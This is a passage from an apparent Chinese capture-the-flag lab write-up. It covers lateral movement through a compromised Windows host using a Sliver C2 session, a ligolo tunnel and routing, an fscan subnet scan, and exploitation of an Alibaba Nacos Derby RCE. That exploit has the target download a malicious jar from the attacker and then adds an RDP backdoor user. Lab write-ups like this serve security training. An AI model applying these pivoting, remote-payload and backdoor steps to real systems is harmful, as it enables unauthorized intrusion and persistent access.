INFO[3565] Starting tunnel to WORKGROUP\WIN-IIRV8J5O5Q1$@WIN-IIRV8J5O5Q1 (a011f4877d14)
```

此时查看ipconfig

```
[server] sliver (EXCLUSIVE_HAY) > ifconfig

+--------------------------------------+
| 以太网实例 1                         |
+--------------------------------------+
| # | IP Addresses | MAC Address       |
+---+--------------+-------------------+
| 7 | 10.0.0.56/24 | a0:11:f4:87:7d:14 |
+--------------------------------------+

+--------------------------------------+
| 以太网实例 2                         |
+--------------------------------------+
| # | IP Addresses | MAC Address       |
+---+--------------+-------------------+
| 8 | 10.5.0.66/24 | 90:1f:74:94:07:eb |
+--------------------------------------+
3 adapters not shown.
```

最后设置路由

sudo ip route add 10.5.0.0/24 dev tun3

### initial scan

```
[server] sliver (EXCLUSIVE_HAY) > upload /opt/fscan.exe

[*] Wrote 1 file successfully to C:\Windows\system32\fscan.exe

[server] sliver (EXCLUSIVE_HAY) > shell

┃ This action is bad OPSEC, are you an adult?
┃

[*] Wait approximately 10 seconds after exit, and press <enter> to continue
[*] Opening shell tunnel (EOF to exit) ...

[*] Started remote shell with pid 5660

PS C:\Windows\system32> fscan.exe -h 10.5.0.0/24
fscan.exe -h 10.5.0.0/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 10.5.0.23       is alive
(icmp) Target 10.5.0.66       is alive
[*] Icmp alive hosts len is: 2
10.5.0.23:135 open
10.5.0.23:8848 open
10.5.0.23:445 open
10.5.0.66:445 open
10.5.0.23:139 open
10.5.0.66:139 open
10.5.0.66:135 open
10.5.0.66:80 open
[*] alive ports len is: 8
start vulscan
[*] NetBios 10.5.0.23       WORKGROUP\WIN-5V991SP6TBO
[*] NetInfo
[*]10.5.0.66
   [->]WIN-IIRV8J5O5Q1
   [->]10.0.0.56
   [->]10.5.0.66
[*] NetInfo
[*]10.5.0.23
   [->]WIN-5V991SP6TBO
   [->]10.5.0.23
[*] WebTitle http://10.5.0.23:8848     code:404 len:431    title:HTTP Status 404 – Not Found
[*] WebTitle http://10.5.0.66          code:200 len:282    title:None
[+] PocScan http://10.5.0.23:8848 poc-yaml-alibaba-nacos
已完成 8/8
[*] 扫描结束,耗时: 9.870119s
```

listener_add --addr 0.0.0.0:5000 --to 127.0.0.1:5000 --tcp

### abuse the nacos derby rce vul

<https://github.com/HACK-THE-WORLD/nacos-poc>

这个poc需要nacos反连下载恶意jar文件rce，ligolo的端口转发配合tun可以轻松办到这点，但是考虑到该poc需要长时间爆破，我们在10.5.0.66上安装python（使用管理员权限打开安装包），并导入requests、flask包

```
##在出网机器运行导出pkg
pip download requests -d requests_pkg
##导入pkg
pip install --no-index --find-links=requests_pkg requests
```

配置好config后执行exploit.py添加rdp后门用户即可获取flag4

[pentest](/tags/pentest)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[下一篇

cyberstrikelab lab15 wp](/archives/cyberstrikelab-lab15)
[上一篇

Googlectf2025-lost-in-transliteration-writeup](/archives/rltznt1rgac7hq1w)
